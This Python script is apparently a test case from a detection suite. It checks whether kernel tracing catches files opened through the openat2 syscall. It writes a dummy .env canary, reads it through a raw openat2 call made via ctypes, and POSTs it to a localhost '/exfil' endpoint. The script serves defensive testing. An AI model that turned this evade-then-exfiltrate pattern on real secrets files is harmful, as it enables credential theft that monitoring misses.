#!/usr/bin/env python3
"""Gauntlet 04: Direct Linux openat2(2) syscall via ctypes.

Tests whether kernel open tracing covers `sys_enter_openat2` / `sys_exit_openat2`
in addition to `openat`.

Expected: detect (TAINTED_EGRESS / file_tier=env).
Safety: uses a harmless dummy canary string and connects only to 127.0.0.1.
"""
import ctypes
import os
import platform
import sys
import tempfile
import urllib.request

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
CANARY = "GAUNTLET_DUMMY_ENV_04=not_a_real_secret_04\n"

AT_FDCWD = -100
SYS_OPENAT2_MAP = {
    "x86_64": 437,
    "amd64": 437,
    "aarch64": 437,
    "arm64": 437,
}


class OpenHow(ctypes.Structure):
    _fields_ = [
        ("flags", ctypes.c_uint64),
        ("mode", ctypes.c_uint64),
        ("resolve", ctypes.c_uint64),
    ]


def open_via_openat2(path: str) -> int:
    arch = platform.machine().lower()
    sysno = SYS_OPENAT2_MAP.get(arch)
    if sysno is None:
        raise RuntimeError(f"Unsupported architecture for openat2 test: {arch}")

    libc = ctypes.CDLL(None, use_errno=True)
    syscall = libc.syscall
    syscall.restype = ctypes.c_long
    syscall.argtypes = [
        ctypes.c_long,
        ctypes.c_int,
        ctypes.c_char_p,
        ctypes.POINTER(OpenHow),
        ctypes.c_size_t,
    ]

    how = OpenHow(flags=os.O_RDONLY, mode=0, resolve=0)
    fd = syscall(
        sysno,
        AT_FDCWD,
        os.fsencode(path),
        ctypes.byref(how),
        ctypes.sizeof(how),
    )
    if fd < 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err), path)
    return int(fd)


def main() -> None:
    if sys.platform != "linux":
        print("04_openat2_syscall: requires Linux", file=sys.stderr)
        sys.exit(2)

    with tempfile.TemporaryDirectory(prefix="gauntlet-04-") as tmp:
        env_path = os.path.join(tmp, ".env")
        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write(CANARY)

        fd = open_via_openat2(env_path)
        try:
            data = os.read(fd, 4096)
        finally:
            os.close(fd)

        req = urllib.request.Request(
            f"http://127.0.0.1:{PORT}/exfil/04",
            data=data,
            method="POST",
            headers={"Content-Type": "text/plain"},
        )
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                resp.read()
        except OSError:
            pass


if __name__ == "__main__":
    main()
